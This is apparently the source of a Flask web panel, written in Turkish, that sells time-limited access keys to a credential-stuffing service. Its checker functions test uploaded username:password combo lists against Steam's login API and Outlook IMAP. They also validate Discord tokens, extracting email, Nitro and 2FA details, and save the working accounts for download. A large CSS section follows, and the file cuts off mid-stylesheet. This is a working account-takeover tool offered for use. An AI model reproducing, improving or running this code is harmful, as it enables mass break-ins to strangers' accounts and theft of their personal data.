import os
import json
import time
import uuid
import base64
import random
import imaplib
import re
import sys
import logging
from datetime import datetime, timedelta
from functools import wraps
from concurrent.futures import ThreadPoolExecutor, as_completed

import requests
from flask import Flask, render_template_string, request, redirect, url_for, flash, send_file, session
from werkzeug.utils import secure_filename
from Crypto.PublicKey import RSA
from Crypto.Cipher import PKCS1_v1_5

# ==================== TERMINAL SESSİZ ====================
logging.getLogger("werkzeug").setLevel(logging.ERROR)
logging.getLogger("urllib3").setLevel(logging.ERROR)

# ==================== CONFIG ====================
SECRET_KEY = "degistir-bunu-gizli-anahtar-2024"
FOUNDER_PASSWORD = "husobro"
UPLOAD_FOLDER = "uploads"
RESULT_FOLDER = "results"
KEYS_FILE = "keys.json"
MAX_WORKERS = 5
REQUEST_TIMEOUT = 15
TASK_ID_RE = re.compile(r"^[a-f0-9]{32}$")

os.makedirs(UPLOAD_FOLDER, exist_ok=True)
os.makedirs(RESULT_FOLDER, exist_ok=True)

KEY_DURATIONS = {
    "1h":  {"label": "1 Saat",     "minutes": 60},
    "6h":  {"label": "6 Saat",     "minutes": 360},
    "12h": {"label": "12 Saat",    "minutes": 720},
    "1d":  {"label": "1 Gün",      "minutes": 1440},
    "3d":  {"label": "3 Gün",      "minutes": 4320},
    "7d":  {"label": "7 Gün",      "minutes": 10080},
    "30d": {"label": "30 Gün",     "minutes": 43200},
    "inf": {"label": "♾️ Sınırsız", "minutes": None},
}

app = Flask(__name__)
app.secret_key = SECRET_KEY
app.permanent_session_lifetime = timedelta(days=30)

# ==================== KEY MANAGEMENT ====================
_key_cache = {"data": None, "mtime": 0.0}

def load_keys():
    if not os.path.exists(KEYS_FILE):
        return {}
    try:
        mtime = os.path.getmtime(KEYS_FILE)
        if _key_cache["data"] is not None and _key_cache["mtime"] == mtime:
            return _key_cache["data"]
        with open(KEYS_FILE, "r", encoding="utf-8") as f:
            data = json.load(f)
        _key_cache["data"] = data
        _key_cache["mtime"] = mtime
        return data
    except Exception:
        return {}

def save_keys(keys):
    with open(KEYS_FILE, "w", encoding="utf-8") as f:
        json.dump(keys, f, indent=2, ensure_ascii=False)
    _key_cache["data"] = keys
    _key_cache["mtime"] = os.path.getmtime(KEYS_FILE)

def generate_key(dur):
    info = KEY_DURATIONS.get(dur)
    if not info:
        return None, None
    key = uuid.uuid4().hex[:16].upper()
    keys = load_keys()
    now = datetime.now()
    exp = None if info["minutes"] is None else (now + timedelta(minutes=info["minutes"])).isoformat()
    keys[key] = {"created": now.isoformat(), "expires": exp,
                 "label": info["label"], "duration": dur, "revoked": False}
    save_keys(keys)
    return key, info["label"]

def validate_key(key):
    keys = load_keys()
    if key not in keys:
        return False, "Geçersiz key."
    info = keys[key]
    if info.get("revoked"):
        return False, "Key iptal edilmiş."
    exp = info.get("expires")
    if exp and datetime.now() > datetime.fromisoformat(exp):
        return False, "Key süresi dolmuş."
    return True, info

def get_key_info(key):
    info = load_keys().get(key, {})
    exp = info.get("expires")
    if exp is None:
        return "♾️ Sınırsız", 100
    remaining = (datetime.fromisoformat(exp) - datetime.now()).total_seconds()
    if remaining <= 0:
        return "Süresi doldu", 0
    d, h, m = int(remaining // 86400), int((remaining % 86400) // 3600), int((remaining % 3600) // 60)
    if d > 0:
        txt = f"{d}g {h}s"
    elif h > 0:
        txt = f"{h}s {m}dk"
    else:
        txt = f"{m}dk"
    total_min = KEY_DURATIONS.get(info.get("duration", "1d"), {}).get("minutes")
    pct = int((remaining / (total_min * 60)) * 100) if total_min else 100
    return txt, min(100, max(0, pct))

def delete_key(key):
    keys = load_keys()
    if key in keys:
        del keys[key]
        save_keys(keys)
        return True
    return False

def revoke_key(key):
    keys = load_keys()
    if key in keys:
        keys[key]["revoked"] = True
        save_keys(keys)
        return True
    return False

def bulk_delete(predicate):
    keys = load_keys()
    to_remove = [k for k, v in keys.items() if predicate(k, v)]
    for k in to_remove:
        del keys[k]
    save_keys(keys)
    return len(to_remove)

def compute_key_stats(keys, now=None):
    if now is None:
        now = datetime.now()
    stats = {"total": len(keys), "active": 0, "expired": 0, "revoked": 0, "infinite": 0}
    for k, v in keys.items():
        if v.get("revoked"):
            stats["revoked"] += 1
        else:
            exp = v.get("expires")
            if exp is None:
                stats["infinite"] += 1
                stats["active"] += 1
            elif datetime.fromisoformat(exp) < now:
                stats["expired"] += 1
            else:
                stats["active"] += 1
    return stats

def avatar_color(key):
    c = ["#66c0f4", "#1a9fff", "#417a9b", "#5ba639", "#e50914", "#c77b00"]
    return c[sum(ord(x) for x in key) % len(c)]

def gen_captcha():
    a, b = random.randint(1, 12), random.randint(1, 12)
    op = random.choice(["+", "+", "-", "*"])
    if op == "+":
        ans = a + b
    elif op == "-":
        if a < b:
            a, b = b, a
        ans = a - b
    else:
        a, b = random.randint(1, 6), random.randint(1, 6)
        ans = a * b
    return f"{a} {op} {b}", str(ans)

def login_required(f):
    @wraps(f)
    def d(*a, **k):
        if not session.get("key"):
            return redirect(url_for("index"))
        if not validate_key(session["key"])[0]:
            session.clear()
            flash("Oturum sona erdi.", "error")
            return redirect(url_for("index"))
        return f(*a, **k)
    return d

def founder_required(f):
    @wraps(f)
    def d(*a, **k):
        if not session.get("founder"):
            return redirect(url_for("founder_login"))
        return f(*a, **k)
    return d

# ==================== CHECKERS ====================
def check_steam(u, p):
    try:
        h = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"}
        r = requests.get(
            "https://api.steampowered.com/IAuthenticationService/GetPasswordRSAPublicKey/v1/",
            params={"account_name": u}, timeout=REQUEST_TIMEOUT, headers=h,
        )
        rsa = r.json().get("response", {})
        if not rsa.get("publickey_mod"):
            return False
        pub = RSA.construct((int(rsa["publickey_mod"], 16), int(rsa["publickey_exp"], 16)))
        enc = base64.b64encode(PKCS1_v1_5.new(pub).encrypt(p.encode())).decode()
        b = requests.post(
            "https://api.steampowered.com/IAuthenticationService/BeginAuthSessionViaCredentials/v1/",
            data={"account_name": u, "encrypted_password": enc,
                  "encryption_timestamp": rsa["timestamp"],
                  "remember_login": "false", "platform_type": "2",
                  "persistence": "1", "website_id": "Community"},
            timeout=REQUEST_TIMEOUT, headers=h,
        )
        resp = b.json().get("response", {})
        return resp.get("eresult") == 1
    except Exception:
        return False

def check_hotmail(e, p):
    try:
        m = imaplib.IMAP4_SSL("outlook.office365.com", timeout=REQUEST_TIMEOUT)
        try:
            m.login(e, p)
            m.select("inbox")
            m.logout()
            return True
        except imaplib.IMAP4.error:
            try:
                m.logout()
            except Exception:
                pass
            return False
    except Exception:
        return False

def check_discord(t):
    try:
        r = requests.get(
            "https://discord.com/api/v10/users/@me",
            headers={"Authorization": t.strip(), "User-Agent": "Mozilla/5.0"},
            timeout=REQUEST_TIMEOUT,
        )
        if r.status_code == 200:
            d = r.json()
            disc = d.get("discriminator")
            if disc and disc != "0":
                tag = f"{d.get('username','?')}#{disc}"
            else:
                tag = d.get("username", "?")
            nitro = d.get("premium_type", 0) in [1, 2, 3]
            info = f"{tag} | {d.get('email','')} | {'Nitro' if nitro else '-'} | {'2FA' if d.get('mfa_enabled') else '-'}"
            return True, info
        return False, f"HTTP {r.status_code}"
    except Exception:
        return False, "Hata"

# ==================== PROCESS ====================
def _process_line(line, checker):
    line = line.strip()
    if not line:
        return None
    if checker == "discord":
        ok, info = check_discord(line)
        return (True, f"{line}:{info}") if ok else None
    if ":" not in line:
        return None
    u, p = line.split(":", 1)
    u, p = u.strip(), p.strip()
    if checker == "steam" and check_steam(u, p):
        return (True, f"{u}:{p}")
    if checker == "hotmail" and check_hotmail(u, p):
        return (True, f"{u}:{p}")
    return None

def process(task_id, path, checker):
    try:
        with open(path, "r", encoding="utf-8", errors="ignore") as f:
            lines = [l.strip() for l in f.readlines() if l.strip()]
        valid = []
        with ThreadPoolExecutor(max_workers=MAX_WORKERS) as ex:
            futures = {ex.submit(_process_line, line, checker): line for line in lines}
            for fut in as_completed(futures):
                try:
                    res = fut.result()
                    if res:
                        valid.append(res[1])
                except Exception:
                    pass
        with open(os.path.join(RESULT_FOLDER, f"{task_id}.txt"), "w", encoding="utf-8") as f:
            f.write("\n".join(valid))
        with open(os.path.join(RESULT_FOLDER, f"{task_id}.done"), "w") as f:
            f.write(str(len(lines)))
    except Exception:
        with open(os.path.join(RESULT_FOLDER, f"{task_id}.txt"), "w", encoding="utf-8") as f:
            f.write("")
        with open(os.path.join(RESULT_FOLDER, f"{task_id}.done"), "w") as f:
            f.write("0")

def process_steam(t, p): process(t, p, "steam")
def process_hotmail(t, p): process(t, p, "hotmail")
def process_discord(t, p): process(t, p, "discord")

# ==================== SVG LOGOS ====================
STEAM_LOGO = """<svg viewBox="0 0 24 24" xmlns="http://www.w3.org/2000/svg"><path d="M11.979 0C5.678 0 .511 4.86 0 11.036l6.448 2.667c.546-.372 1.204-.594 1.913-.594.03 0 .06 0 .089.001l2.868-4.155V8.9c0-2.093 1.7-3.793 3.793-3.793s3.793 1.7 3.793 3.793-1.7 3.793-3.793 3.793h-.088l-4.096 2.924c0 .025.001.05.001.075 0 1.736-1.408 3.144-3.144 3.144-1.582 0-2.895-1.17-3.109-2.69L.122 13.853C.897 19.336 5.658 23.5 11.325 23.5c6.112 0 11.098-4.575 11.098-10.68V10.32c-.001-6.117-4.33-10.32-10.444-10.32z"/></svg>"""
OUTLOOK_LOGO = """<svg viewBox="0 0 24 24" xmlns="http://www.w3.org/2000/svg" fill="currentColor"><path d="M2 6.5v11c0 .8.7 1.5 1.5 1.5H11V5H3.5C2.7 5 2 5.7 2 6.5zm10 10.5h8.5c.8 0 1.5-.7 1.5-1.5v-3h-10v4.5zm10-5.5V8.5c0-.8-.7-1.5-1.5-1.5H12v4.5h10z"/></svg>"""
DISCORD_LOGO = """<svg viewBox="0 0 24 24" xmlns="http://www.w3.org/2000/svg"><path d="M20.317 4.3698a19.7913 19.7913 0 00-4.8851-1.5152.0741.0741 0 00-.0785.0371c-.211.3753-.4447.8648-.6083 1.2495-1.8447-.2762-3.68-.2762-5.4868 0-.1636-.3933-.4058-.8742-.6177-1.2495a.077.077 0 00-.0785-.037 19.7363 19.7363 0 00-4.8852 1.515.0699.0699 0 00-.0321.0277C.5334 9.0458-.319 13.5799.0992 18.0578a.0824.0824 0 00.0312.0561c2.0528 1.5076 4.0413 2.4228 5.9929 3.0294a.0777.0777 0 00.0842-.0276c.4616-.6304.8731-1.2952 1.226-1.9942a.076.076 0 00-.0416-.1057c-.6528-.2476-1.2743-.5495-1.8722-.8923a.077.077 0 01-.0076-.1277c.1258-.0943.2517-.1923.3718-.2914a.0743.0743 0 01.0776-.0105c3.9278 1.7933 8.18 1.7933 12.0614 0a.0739.0739 0 01.0785.0095c.1202.099.246.1981.3728.2924a.077.077 0 01-.0066.1276 12.2986 12.2986 0 01-1.873.8914.0766.0766 0 00-.0407.1067c.3604.698.7719 1.3628 1.225 1.9932a.076.076 0 00.0842.0286c1.961-.6067 3.9495-1.5219 6.0023-3.0294a.077.077 0 00.0313-.0552c.5004-5.177-.8382-9.6739-3.5485-13.6604a.061.061 0 00-.0312-.0286zM8.02 15.3312c-1.1825 0-2.1569-1.0857-2.1569-2.419 0-1.3332.9555-2.4189 2.157-2.4189 1.2108 0 2.1757 1.0952 2.1568 2.419 0 1.3332-.9555 2.4189-2.1569 2.4189zm7.9748 0c-1.1825 0-2.1569-1.0857-2.1569-2.419 0-1.3332.9554-2.4189 2.1569-2.4189 1.2108 0 2.1757 1.0952 2.1568 2.419 0 1.3332-.946 2.4189-2.1568 2.4189Z"/></svg>"""
ROBLOX_LOGO = """<svg viewBox="0 0 24 24" xmlns="http://www.w3.org/2000/svg"><path d="M5.5 3L3 5.5 5.5 8 8 5.5 5.5 3zM12 3l-2.5 2.5L12 8l2.5-2.5L12 3zM18.5 3L16 5.5 18.5 8 21 5.5 18.5 3zM5.5 9.5L3 12l2.5 2.5L8 12 5.5 9.5zM12 9.5L9.5 12l2.5 2.5L14.5 12 12 9.5zM18.5 9.5L16 12l2.5 2.5L21 12 18.5 9.5zM5.5 16L3 18.5 5.5 21 8 18.5 5.5 16zM12 16l-2.5 2.5L12 21l2.5-2.5L12 16zM18.5 16L16 18.5 18.5 21 21 18.5 18.5 16z"/></svg>"""
PLAY_ICON = """<svg viewBox="0 0 24 24" fill="currentColor"><path d="M8 5v14l11-7z"/></svg>"""
INFO_ICON = """<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><circle cx="12" cy="12" r="10"/><line x1="12" y1="16" x2="12" y2="12"/><line x1="12" y1="8" x2="12.01" y2="8"/></svg>"""
UPLOAD_ICON = """<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M21 15v4a2 2 0 01-2 2H5a2 2 0 01-2-2v-4"/><polyline points="17 8 12 3 7 8"/><line x1="12" y1="3" x2="12" y2="15"/></svg>"""

# ==================== CSS ====================
STYLE = """
<style>
:root {
    --nf-bg: #0e1217;
    --nf-red: #e50914;
    --st-blue: #66c0f4;
    --st-blue-dark: #1a9fff;
    --st-green: #5ba639;
    --st-text: #c7d5e0;
    --text: #fff;
    --text-dim: #8f98a0;
    --text-muted: #667180;
    --border: rgba(102,192,244,0.1);
    --border-strong: rgba(102,192,244,0.25);
    --success: #46d369;
    --warning: #f59e0b;
}
* { box-sizing: border-box; margin: 0; padding: 0; }
html, body { height: 100%; }
body {
    font-family: 'Inter', 'Motiva Sans', 'Helvetica Neue', Arial, sans-serif;
    background: var(--nf-bg);
    color: var(--text);
    min-height: 100vh;
    overflow-x: hidden;
    -webkit-font-smoothing: antialiased;
}
a { color: inherit; text-decoration: none; }
button { font-family: inherit; }
svg { display: block; }

/* INTRO */
.nf-intro {
    position: fixed; inset: 0; z-index: 99999;
    background: radial-gradient(ellipse at center, #1b2838 0%, #000 80%);
    display: flex; align-items: center; justify-content: center;
    animation: nfIntroOut 4s ease-out forwards;
}
@keyframes nfIntroOut {
    0%, 82% { opacity: 1; visibility: visible; }
    100% { opacity: 0; visibility: hidden; }
}
.intro-stage {
    position: relative; display: flex; align-items: center; gap: 40px;
    animation: introZoom 4s cubic-bezier(0.5, 0, 0.3, 1) forwards;
}
@keyframes introZoom {
    0%, 65% { transform: scale(1); opacity: 1; }
    100% { transform: scale(7); opacity: 0; }
}
.intro-m {
    font-family: 'Anton', 'Bebas Neue', sans-serif;
    font-size: 260px; line-height: 1;
    background: linear-gradient(180deg, #66c0f4 0%, #1a9fff 100%);
    -webkit-background-clip: text; -webkit-text-fill-color: transparent;
    background-clip: text;
    filter: drop-shadow(0 0 40px rgba(102,192,244,0.9)) drop-shadow(0 0 100px rgba(102,192,244,0.5));
    letter-spacing: -10px;
    position: relative; z-index: 2;
}
.intro-bar {
    width: 220px; height: 4px;
    background: linear-gradient(90deg, transparent, var(--st-blue), transparent);
    box-shadow: 0 0 30px rgba(102,192,244,0.9);
}
.intro-word {
    position: absolute; top: calc(100% + 40px); left: 50%;
    transform: translateX(-50%);
    font-family: 'Bebas Neue', 'Anton', sans-serif;
    font-size: 40px; letter-spacing: 0.6em;
    background: linear-gradient(180deg, #fff, #66c0f4);
    -webkit-background-clip: text; -webkit-text-fill-color: transparent;
    background-clip: text;
    text-transform: uppercase; opacity: 0; white-space: nowrap;
    animation: wordIn 1.2s 1.1s forwards;
}
@keyframes wordIn {
    0% { opacity: 0; letter-spacing: 1em; }
    100% { opacity: 1; letter-spacing: 0.4em; }
}

/* HEADER */
.nf-header {
    position: fixed; top: 0; left: 0; right: 0; z-index: 100;
    display: flex; align-items: center; gap: 32px;
    padding: 14px 4%;
    background: linear-gradient(180deg, rgba(23,26,33,0.98) 0%, rgba(23,26,33,0.85) 70%, transparent 100%);
    transition: all 0.3s;
    border-bottom: 1px solid transparent;
}
.nf-header.solid {
    background: rgba(14,18,23,0.98);
    border-bottom-color: var(--border);
    box-shadow: 0 4px 30px rgba(0,0,0,0.6);
}
.nf-logo {
    display: flex; align-items: center; gap: 10px;
    font-family: 'Anton', 'Bebas Neue', sans-serif;
    font-size: 26px;
    background: linear-gradient(135deg, #66c0f4, #1a9fff);
    -webkit-background-clip: text; -webkit-text-fill-color: transparent;
    background-clip: text;
    letter-spacing: -1px; white-space: nowrap; line-height: 1;
}
.nf-logo svg { width: 28px; height: 28px; fill: var(--st-blue); flex-shrink: 0; }
.nf-logo span { color: #fff; font-size: 15px; letter-spacing: 2px; margin-left: 4px; -webkit-text-fill-color: #fff; }
.nf-nav { display: flex; gap: 4px; align-items: center; font-size: 13px; font-weight: 500; }
.nf-nav a {
    padding: 8px 14px; border-radius: 3px;
    color: var(--text-dim); transition: all 0.2s; font-weight: 600;
}
.nf-nav a:hover { color: #fff; background: rgba(102,192,244,0.08); }
.nf-nav a.active {
    color: #fff;
    background: linear-gradient(180deg, rgba(102,192,244,0.2), rgba(102,192,244,0.05));
    box-shadow: inset 0 -2px 0 var(--st-blue);
}
.nf-user { margin-left: auto; display: flex; align-items: center; gap: 12px; }
.nf-user-avatar {
    width: 34px; height: 34px; border-radius: 4px;
    display: flex; align-items: center; justify-content: center;
    font-family: 'JetBrains Mono', monospace;
    font-weight: 800; font-size: 12px;
    color: #0e1217;
    background: linear-gradient(135deg, var(--st-blue), var(--st-blue-dark));
    box-shadow: 0 4px 12px rgba(102,192,244,0.4);
    position: relative;
}
.nf-user-avatar::after {
    content: '';
    position: absolute; bottom: -3px; right: -3px;
    width: 10px; height: 10px; background: var(--success);
    border: 2px solid var(--nf-bg); border-radius: 50%;
}
.nf-user-info {
    display: flex; flex-direction: column;
    font-size: 11px; color: var(--text-dim);
    line-height: 1.3; font-family: 'JetBrains Mono', monospace;
}
.nf-user-info strong { color: #fff; font-size: 11px; font-weight: 700; }
.nf-logout {
    padding: 7px 14px; border-radius: 3px;
    background: rgba(102,192,244,0.08);
    border: 1px solid var(--border-strong);
    color: var(--st-blue);
    font-size: 11px; font-weight: 700;
    text-transform: uppercase; letter-spacing: 0.08em;
    transition: all 0.2s; cursor: pointer;
}
.nf-logout:hover { background: var(--nf-red); border-color: var(--nf-red); color: #fff; }

.nf-main { padding-top: 72px; min-height: 100vh; }

/* HERO */
.nf-hero {
    position: relative; min-height: 68vh;
    display: flex; align-items: center;
    padding: 60px 5% 80px;
    overflow: hidden; isolation: isolate;
}
.hero-bg {
    position: absolute; inset: 0; z-index: -2;
    background:
        radial-gradient(ellipse 60% 80% at 15% 40%, rgba(26,159,255,0.18), transparent 60%),
        radial-gradient(ellipse 50% 70% at 85% 60%, rgba(42,71,94,0.3), transparent 60%),
        linear-gradient(180deg, #1b2838 0%, #0e1217 100%);
}
.hero-bg::after {
    content: ''; position: absolute; inset: 0;
    background: linear-gradient(180deg, transparent 40%, var(--nf-bg) 100%);
}
.hero-content {
    max-width: 660px; position: relative; z-index: 2;
    animation: heroIn 1s cubic-bezier(0.16, 1, 0.3, 1);
}
@keyframes heroIn {
    0% { opacity: 0; transform: translateY(30px); }
    100% { opacity: 1; transform: translateY(0); }
}
.hero-badge {
    display: inline-flex; align-items: center; gap: 8px;
    padding: 6px 12px;
    background: rgba(102,192,244,0.1);
    border: 1px solid rgba(102,192,244,0.3);
    border-radius: 3px;
    font-size: 11px; font-weight: 700;
    letter-spacing: 0.2em; color: var(--st-blue);
    text-transform: uppercase; margin-bottom: 22px;
    font-family: 'JetBrains Mono', monospace;
}
.hero-badge::before { content: '●'; color: var(--success); }
.hero-title {
    font-family: 'Anton', 'Bebas Neue', sans-serif;
    font-size: clamp(56px, 9vw, 110px);
    line-height: 0.92; letter-spacing: -2px;
    background: linear-gradient(180deg, #fff 0%, #66c0f4 100%);
    -webkit-background-clip: text; -webkit-text-fill-color: transparent;
    background-clip: text;
    margin-bottom: 24px;
    font-weight: 400; text-transform: uppercase;
}
.hero-desc {
    font-size: clamp(15px, 1.6vw, 18px);
    color: var(--st-text);
    line-height: 1.55; margin-bottom: 20px; max-width: 540px;
}
.hero-meta {
    display: flex; align-items: center; gap: 12px;
    font-size: 12px; color: var(--text-dim);
    margin-bottom: 28px; flex-wrap: wrap;
    font-family: 'JetBrains Mono', monospace;
}
.hero-meta .match { color: var(--success); font-weight: 700; }
.hero-meta .tag {
    padding: 3px 8px;
    border: 1px solid rgba(102,192,244,0.3);
    background: rgba(102,192,244,0.06);
    border-radius: 3px;
    font-size: 10px; color: var(--st-blue);
    text-transform: uppercase; letter-spacing: 0.1em; font-weight: 700;
}
.hero-buttons { display: flex; gap: 12px; flex-wrap: wrap; }
.btn-play, .btn-info {
    display: inline-flex; align-items: center; gap: 10px;
    padding: 14px 32px; border-radius: 3px;
    font-size: 15px; font-weight: 700;
    border: none; cursor: pointer;
    transition: all 0.2s; text-decoration: none;
}
.btn-play {
    background: linear-gradient(180deg, #66c0f4 0%, #1a9fff 100%);
    color: #0e1217;
    box-shadow: 0 4px 20px rgba(26,159,255,0.4);
}
.btn-play:hover { transform: translateY(-2px); box-shadow: 0 8px 30px rgba(26,159,255,0.6); }
.btn-play svg { width: 20px; height: 20px; }
.btn-info {
    background: rgba(102,192,244,0.08);
    color: var(--st-blue);
    border: 1px solid rgba(102,192,244,0.3);
}
.btn-info:hover { background: rgba(102,192,244,0.15); border-color: var(--st-blue); transform: translateY(-2px); }
.btn-info svg { width: 20px; height: 20px; }

/* ROWS + CARDS */
.nf-row { padding: 20px 0 40px; position: relative; z-index: 5; margin-top: -40px; }
.row-head {
    display: flex; align-items: center; justify-content: space-between;
    padding: 0 5% 14px;
}
.row-title {
    font-family: 'Bebas Neue', 'Anton', sans-serif;
    font-size: 22px; font-weight: 400;
    color: #fff; letter-spacing: 0.08em;
    text-transform: uppercase;
    padding-left: 12px;
    border-left: 3px solid var(--st-blue);
}
.row-more {
    font-size: 11px; color: var(--text-dim);
    font-weight: 700; text-transform: uppercase;
    letter-spacing: 0.1em; opacity: 0;
    transition: opacity 0.2s;
    font-family: 'JetBrains Mono', monospace;
}
.nf-row:hover .row-more { opacity: 1; color: var(--st-blue); }
.row-track {
    display: flex; gap: 12px;
    padding: 30px 5% 50px;
    overflow-x: auto;
    scroll-behavior: smooth;
    scrollbar-width: none;
}
.row-track::-webkit-scrollbar { display: none; }

.nf-card {
    flex: 0 0 340px; position: relative;
    cursor: pointer;
    transition: transform 0.35s cubic-bezier(0.16, 1, 0.3, 1);
    transform-origin: center; z-index: 1;
}
.nf-card:hover { transform: scale(1.06); z-index: 20; }
.nf-card-thumb {
    width: 100%; aspect-ratio: 16/9;
    border-radius: 3px; overflow: hidden;
    display: flex; align-items: center; justify-content: center;
    position: relative;
    box-shadow: 0 4px 20px rgba(0,0,0,0.6);
    transition: all 0.3s;
    border: 1px solid rgba(102,192,244,0.08);
}
.nf-card:hover .nf-card-thumb {
    box-shadow: 0 20px 50px -10px rgba(0,0,0,0.9), 0 0 0 1px rgba(102,192,244,0.4);
    border-color: rgba(102,192,244,0.4);
}
.nf-card-thumb.steam {
    background:
        radial-gradient(circle at 30% 30%, rgba(102,192,244,0.4), transparent 60%),
        linear-gradient(135deg, #1b2838 0%, #0e1217 100%);
}
.nf-card-thumb.hotmail {
    background:
        radial-gradient(circle at 30% 30%, rgba(0,120,212,0.5), transparent 60%),
        linear-gradient(135deg, #2a475e 0%, #0e1217 100%);
}
.nf-card-thumb.discord {
    background:
        radial-gradient(circle at 30% 30%, rgba(88,101,242,0.4), transparent 60%),
        linear-gradient(135deg, #3d4a8f 0%, #0e1217 100%);
}
.nf-card-thumb.roblox {
    background:
        radial-gradient(circle at 30% 30%, rgba(245,158,11,0.4), transparent 60%),
        linear-gradient(135deg, #4a3a1a 0%, #0e1217 100%);
}
.nf-card-thumb svg { width: 64px; height: 64px; fill: var(--st-blue); opacity: 0.95; }
.nf-card-thumb.hotmail svg { fill: #4da3ff; }
.nf-card-thumb.discord svg { fill: #8c9eff; }
.nf-card-thumb.roblox svg { fill: var(--warning); }
.nf-card-thumb::after {
    content: ''; position: absolute; inset: 0;
    background: linear-gradient(180deg, transparent 40%, rgba(0,0,0,0.85) 100%);
    pointer-events: none;
}
.nf-card-play {
    position: absolute;
    left: 16px; bottom: 16px;
    width: 48px; height: 48px; border-radius: 50%;
    background: linear-gradient(135deg, var(--st-blue), var(--st-blue-dark));
    display: flex; align-items: center; justify-content: center;
    opacity: 0; transform: translateY(10px);
    transition: all 0.3s; z-index: 2;
    box-shadow: 0 4px 20px rgba(26,159,255,0.6);
}
.nf-card-play svg { width: 20px; height: 20px; fill: #0e1217; }
.nf-card:hover .nf-card-play { opacity: 1; transform: translateY(0); }
.nf-card-label {
    position: absolute; left: 16px; bottom: 20px; right: 76px;
    z-index: 2; transition: opacity 0.3s;
}
.nf-card:hover .nf-card-label { opacity: 0; }
.nf-card-label-title {
    font-family: 'Bebas Neue', 'Anton', sans-serif;
    font-size: 22px; color: #fff;
    letter-spacing: 0.05em;
    text-shadow: 0 2px 10px rgba(0,0,0,0.9);
    line-height: 1;
}
.nf-card-label-sub {
    font-size: 10px; color: var(--st-blue);
    margin-top: 4px; font-weight: 700;
    text-transform: uppercase; letter-spacing: 0.15em;
    font-family: 'JetBrains Mono', monospace;
}
.nf-card-hover {
    position: absolute; inset: auto 0 0 0;
    padding: 16px;
    background: linear-gradient(0deg, rgba(14,18,23,0.98) 60%, transparent 100%);
    border-radius: 0 0 3px 3px;
    opacity: 0; transition: opacity 0.3s;
    z-index: 3;
    border-top: 1px solid var(--border);
}
.nf-card:hover .nf-card-hover { opacity: 1; }
.nf-card-hover-title {
    font-family: 'Bebas Neue', 'Anton', sans-serif;
    font-size: 22px; color: #fff;
    letter-spacing: 0.05em; line-height: 1;
    margin-bottom: 10px;
}
.nf-card-actions { display: flex; gap: 8px; align-items: center; }
.card-action-btn {
    width: 32px; height: 32px; border-radius: 50%;
    border: 1.5px solid rgba(102,192,244,0.3);
    background: rgba(42,71,94,0.6);
    display: flex; align-items: center; justify-content: center;
    color: var(--st-blue);
    cursor: pointer; transition: all 0.2s;
}
.card-action-btn svg { width: 14px; height: 14px; }
.card-action-play {
    background: linear-gradient(135deg, var(--st-blue), var(--st-blue-dark));
    border-color: transparent;
    color: #0e1217;
}
.card-action-play svg { fill: #0e1217; }
.nf-card-meta-line {
    display: flex; align-items: center; gap: 8px;
    font-size: 10px; color: #fff;
    margin-top: 10px; font-weight: 700;
    flex-wrap: wrap;
    font-family: 'JetBrains Mono', monospace;
}
.nf-card-meta-line .match { color: var(--success); }
.nf-card-meta-line .tag {
    padding: 2px 6px;
    border: 1px solid rgba(102,192,244,0.3);
    background: rgba(102,192,244,0.05);
    border-radius: 2px;
    font-size: 9px;
    color: var(--st-blue);
}

/* MAINTENANCE CARD */
.nf-card.maintenance { cursor: not-allowed; opacity: 0.8; }
.nf-card.maintenance:hover { transform: scale(1.02); }
.nf-card.maintenance .nf-card-thumb { border-color: rgba(245,158,11,0.3); }
.nf-card.maintenance:hover .nf-card-thumb {
    box-shadow: 0 20px 50px -10px rgba(0,0,0,0.9), 0 0 0 1px rgba(245,158,11,0.5);
    border-color: rgba(245,158,11,0.5);
}
.maintenance-badge {
    position: absolute;
    top: 12px; right: 12px;
    padding: 5px 10px;
    background: rgba(245,158,11,0.95);
    color: #0e1217;
    font-size: 10px; font-weight: 800;
    letter-spacing: 0.15em;
    text-transform: uppercase;
    border-radius: 3px;
    z-index: 5;
    font-family: 'JetBrains Mono', monospace;
    box-shadow: 0 4px 16px rgba(245,158,11,0.5);
}

/* DETAIL */
.nf-detail {
    min-height: calc(100vh - 72px);
    padding: 60px 5% 80px;
    background:
        radial-gradient(ellipse 60% 50% at 50% 0%, rgba(26,159,255,0.12), transparent 60%),
        linear-gradient(180deg, #1b2838 0%, var(--nf-bg) 40%);
}
.nf-detail-badge {
    display: inline-flex; align-items: center; gap: 8px;
    padding: 6px 12px;
    background: rgba(102,192,244,0.1);
    border: 1px solid rgba(102,192,244,0.3);
    border-radius: 3px;
    font-size: 11px; font-weight: 700;
    letter-spacing: 0.2em; color: var(--st-blue);
    text-transform: uppercase; margin-bottom: 20px;
    font-family: 'JetBrains Mono', monospace;
}
.nf-detail-badge::before { content: '◆'; }
.nf-detail-badge.warning {
    border-color: rgba(245,158,11,0.4);
    color: var(--warning);
    background: rgba(245,158,11,0.1);
}
.nf-detail-title {
    font-family: 'Anton', 'Bebas Neue', sans-serif;
    font-size: clamp(48px, 8vw, 96px);
    line-height: 0.95; letter-spacing: -2px;
    background: linear-gradient(180deg, #fff 0%, #66c0f4 100%);
    -webkit-background-clip: text; -webkit-text-fill-color: transparent;
    background-clip: text;
    margin-bottom: 20px;
    text-transform: uppercase;
    font-weight: 400;
}
.nf-detail-title.warning {
    background: linear-gradient(180deg, #fff 0%, #f59e0b 100%);
    -webkit-background-clip: text;
    background-clip: text;
}
.nf-detail-desc {
    font-size: 16px; color: var(--st-text);
    max-width: 640px; margin-bottom: 40px;
    line-height: 1.6;
}
.nf-detail-form {
    max-width: 700px;
    background: linear-gradient(180deg, rgba(27,40,56,0.85), rgba(23,26,33,0.9));
    border: 1px solid var(--border-strong);
    border-radius: 6px;
    padding: 36px;
    box-shadow: 0 20px 60px -20px rgba(0,0,0,0.7);
}
.nf-detail-form-label {
    font-size: 11px; font-weight: 700;
    letter-spacing: 0.15em; color: var(--st-blue);
    text-transform: uppercase;
    margin-bottom: 14px; display: block;
    font-family: 'JetBrains Mono', monospace;
}
.upload-zone {
    position: relative;
    border: 2px dashed rgba(102,192,244,0.25);
    border-radius: 4px;
    padding: 44px 24px;
    text-align: center;
    cursor: pointer;
    transition: all 0.3s;
    background: rgba(14,18,23,0.5);
}
.upload-zone:hover {
    border-color: var(--st-blue);
    background: rgba(102,192,244,0.05);
}
.upload-zone.dragover {
    border-color: var(--st-green);
